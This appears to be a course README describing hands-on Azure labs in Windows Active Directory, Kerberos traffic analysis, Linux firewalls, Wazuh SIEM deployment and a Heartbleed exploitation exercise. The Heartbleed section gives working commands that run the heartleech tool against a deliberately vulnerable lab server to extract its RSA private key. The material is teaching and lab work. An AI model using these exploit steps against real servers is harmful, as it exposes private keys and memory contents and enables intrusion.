# System-Admin-and-Security-Coursework


This repository documents a series of hands-on systems administration and security labs. Each lab is built primarily in Microsoft Azure using virtual machines, and most require a written submission using the provided assignment template. Each section below describes what the assignment covers, what infrastructure it requires, the key tasks involved, and what must be turned in.

---

## Assignment 3 — Installing Windows and Critical Services

### Summary
Stand up a Windows Server 2022 domain controller in Azure and bring core directory and remote-access services online.

### Infrastructure required
- A Windows Server 2022 **Datacenter** (not Core) VM in Azure with at least **2 vCPUs** and **3.6 GB+ RAM**.

### Tasks
- Rename the computer to `lastname_DC1`.
- Install **Active Directory**.
- Fully update the system.
- Create **3 users** (identities don't matter).
- Ensure each user can sign in over an **RDP session**.

### Key technical notes
- Logging on to the DC requires the **"Allow log on through Remote Desktop Services"** right. By default only the Administrators group has it; otherwise it must be granted manually.
- Grant the right via `secpol.msc` → **Local Policies → User Rights Assignment → Allow log on through Remote Desktop Services**, then add the user/group. (Best practice in production is a dedicated security group rather than individual users.)
- Two ways to put a user in the Remote Desktop Users group:
  - **GUI:** Server Manager → Tools → Active Directory Users and Computers → your domain → Users → user account → *Member Of* tab → Add → `Remote Desktop Users`.
  - **CLI:** `net localgroup "remote desktop users" /add "janedoe"` (replace `janedoe` with your created username).

---

## Assignment 4 — Configuring Active Directory


### Summary
Extend the domain by adding a secondary domain controller and configuring Group Policy / password policies.

### Infrastructure required
- A new Windows Server **2019 or 2022 Base Server** VM (e.g., in Azure) to act as the secondary DC.

### Tasks
1. Configure a **secondary domain controller**.
2. Create the new base server instance.
3. **Join the new server to the domain.**
4. Configure basic **password policies** (via Local Security Policy on the DCs, or Group Policy Management).

### Key technical notes
- On the secondary DC, the **primary DNS must point to the IP of the first domain controller** — this is the critical configuration step.

  | | DC1 | DC2 |
  |---|---|---|
  | IP | `10.0.0.X` | `10.0.0.Y` |
  | Netmask | `255.255.255.0` | `255.255.255.0` |
  | Gateway | `10.0.0.1` | `10.0.0.1` |
  | Primary DNS | `127.0.0.1` | `10.0.0.X` ← **important** |
  | Secondary DNS | `1.1.1.1` | `1.1.1.1` |

  `X` / `Y` are whatever Azure assigns.
- When supplying credentials for the domain join, use the `DOMAIN.COM\username` format (e.g., `GREYHAT.COM\username`) with the password from the primary DC, then Select → OK → Next.

### Troubleshooting
- Verify you can **ping between both systems**.

---

## Assignment 5 — Kerberos

### Summary
Observe and analyze Kerberos authentication traffic between the two domain controllers, then explain how and why Kerberos works.

### Required reading
- The MIT Kerberos dialogue: https://web.mit.edu/kerberos/dialogue.html — read it thoroughly **twice**.

### Infrastructure required
- Both the **primary and secondary domain controllers** from earlier assignments, online.
- **Wireshark** and **NMAP** installed on the primary DC (use defaults for Wireshark; select all boxes for NMAP).

### Tasks
- On the primary DC, run `klist`, screenshot it, and explain which system is the KDC.
- In Wireshark, apply the display filter `kerberos.msg_type` and start the capture to watch the **AS-REQ / AS-REP / TGS-REQ / TGS-REP** exchange.
- On the secondary DC, run:
  - `net stop kdc`
  - `klist purge`
  - `dir \\PDC.GREYHAT.COM\netlogon` (to generate Kerberos traffic)
- Back on the primary DC, inspect a **TGS-REP** packet to find the domain and login of the user from the secondary DC; screenshot and explain.

### Written questions to answer
- What does Kerberos try to solve?
- How does Kerberos solve the authentication issue?
- How is Kerberos used today and why is it important?
- Why is time an important part of Kerberos?
- Diagram the Kerberos authentication process and label the key components.

---

## Assignment 6 — Installing and Configuring Linux & Firewalls

### Summary
Build and configure both an Ubuntu and a Red Hat server, run web services on each, and lock them down with host firewalls.

### Infrastructure required
- An **Ubuntu 20.04** VM and a **Red Hat Enterprise Linux 8.2** VM (free-tier sizing is fine), created via the Azure Instance Wizard.

### Tasks — Ubuntu 20.04
- Create users `usera`, `userb`, `userc`, each with a **different password**, **10+ characters**, and a **common word**.
- Verify all users can log in.
- Add user `instructor`; configure passwordless sudo for a group via `visudo`, add `instructor` to it, and verify with `sudo su instructor` → `exit` → `sudo su`.
- Update: `apt-get update && apt-get upgrade`.
- Install Apache: `apt-get install apache2`, start with `systemctl start apache2`, verify with `curl 127.0.0.1`.

### Tasks — Red Hat Enterprise 8.2
- Add `usera`, `userb`, `userc` and a superuser `instructor`.
- Confirm you can **ping the Ubuntu instance**.
- `sudo su`, update with `yum update`.
- Install nginx: `yum install nginx`, start with `systemctl start nginx`, check with `systemctl status nginx` and `curl 127.0.0.1`.

### Tasks — Firewalls
- **Ubuntu (ufw):** default deny; allow SSH on port 22; show rules/logs with `ufw status` and explain each rule.
- **Red Hat (firewalld):** default deny; allow SSH (22) and HTTP/HTTPS (80, 443).
- Determine where logging occurs for the firewalls, Apache2, and nginx.

### Deliverables
- A comparison/contrast write-up of the two installs: were they similar, was one harder, how does each address different user needs (desktop vs. server, minimal installs)?
- Screenshot of the ping test.
- Output of `/etc/group`.
- The relevant section of `/etc/sudoers` you changed.
- `ifconfig` output for both systems.
- `uname -r` on both systems (kernel versions).
- `curl` output of each host polling the other's web server.
- `head -10` of the log files for nginx, apache2, firewalld, and ufw.

---

## Assignment 7 — Exploiting Systems (Heartbleed)

### Summary
Exploit the **Heartbleed** OpenSSL vulnerability against a deliberately vulnerable server and analyze the impact.

### Required reading
- Heartbleed measurement paper: https://jhalderm.com/pub/papers/heartbleed-imc14.pdf
- RSA numbers: https://en.wikipedia.org/wiki/RSA_numbers

### Infrastructure required
- Two Ubuntu VMs (latest; instructions used Ubuntu 22.04) — one runs the vulnerable OpenSSL 1.0.1f server, the other runs the exploit.

### Tasks — Vulnerable server
- Install Docker: `curl -fsSL https://get.docker.com -o get-docker.sh && sh get-docker.sh`
- Pull and run the lab image:
  ```
  sudo docker pull indianajones111/openssl-lab
  sudo docker run -p 8443:8443 indianajones111/openssl-lab
  ```

### Tasks — Exploit instance
- Read www.heartbleed.com.
- Install and build the exploit:
  ```
  apt-get install git
  git clone https://github.com/robertdavidgraham/heartleech
  apt-get install libpcre3 libpcre3-dev
  ```
- Run the exploit:
  ```
  cd heartleech/bin/kali64
  ./heartleech <YOUR SERVER PUBLIC IP>:8443 -autopwn > cracked.key
  openssl rsa -in cracked.key -text -noout > cracked.txt
  cat cracked.txt
  ```

### Clean-up (required)
- Stop the vulnerable container: `docker stop $(docker ps -aq)`
- Remove it permanently: `docker rm $(docker ps -aq)`

### What to turn in
- The output of the exploit, **and** answers to:
  - Why do many consider this the worst internet security vulnerability ever seen?
  - What 3 pieces of information in the exploit output could seriously compromise an organization?
  - Given Heartbleed was rated only medium while ShellShock and Ghost were rated Critical (10), was Heartbleed actually the most serious? Why or why not?

---

## Assignment 8 — Wazuh Auditing

### Summary
Deploy the Wazuh SIEM (manager, indexer, dashboard) via Docker, enroll a second host as an agent, and confirm event collection.

### Infrastructure required
- A first Ubuntu VM for the **Wazuh central components**.
- A second Ubuntu VM to run the **Wazuh agent**.
- Azure inbound ports opened: **443/tcp, 1514/tcp, 1515/tcp, 55000/tcp**.

### Tasks — Wazuh central components (first instance)
- Install Docker Engine + Compose plugin and enable Docker.
- Set the kernel parameter the indexer requires and make it persistent:
  ```
  sudo sysctl -w vm.max_map_count=262144
  echo 'vm.max_map_count=262144' | sudo tee -a /etc/sysctl.conf
  ```
- Add your user to the `docker` group, then re-login.
- Clone the Wazuh Docker repo at the stable tag and enter the single-node directory:
  ```
  git clone https://github.com/wazuh/wazuh-docker.git -b v4.14.5 --depth 1
  cd wazuh-docker/single-node
  ```
- Generate self-signed certs: `docker compose -f generate-indexer-certs.yml run --rm generator`
- Bring the stack up: `docker compose up -d`, then verify with `docker compose ps` (manager, indexer, dashboard all running).
- Browse to `https://<Wazuh Manager IP>`, accept the self-signed cert, and log in (default `admin` / `SecretPassword`).
- **Screenshot the dashboard** once logged in.
- Register an agent via `manage_agents` inside the manager container: add agent name `ubuntu-server-2`, IP `any`, confirm, then extract the **key for agent 001** and copy the hash.

### Tasks — Wazuh agent (second instance)
- Install the agent, substituting your Wazuh server's internal IP:
  ```
  wget https://packages.wazuh.com/4.x/apt/pool/main/w/wazuh-agent/wazuh-agent_4.14.5-1_amd64.deb && sudo WAZUH_MANAGER='<YOUR WAZUH_SERVER IP HERE>' WAZUH_AGENT_NAME='ubuntu-server-2' dpkg -i ./wazuh-agent_4.14.5-1_amd64.deb
  ```
- Reload systemd, enable, start, and verify the agent (`systemctl status wazuh-agent` shows active/running).
- Import the copied hash key via `manage_agents` (`i` → paste hash → `y` → `q`).
- If it won't connect, restart the agent and confirm the Azure inbound ports are open.

### Verification & deliverable
- In the dashboard, go to **Server management → Endpoints summary** (or **Agents**) and confirm the second host shows **Active** (green dot).
- Open the agent's **Threat Hunting** / **Discover** module and filter to that agent (`agent.name: <hostname>`); confirm events are streaming.
- **Submit a screenshot of the Wazuh Dashboard showing 2 hosts.**

---
- Almost everything runs in **Microsoft Azure**; remember to open the appropriate **inbound ports** in the Azure network security group when a service must be reached externally.
- Screenshots are a recurring deliverable — capture them as you go rather than reconstructing them later.
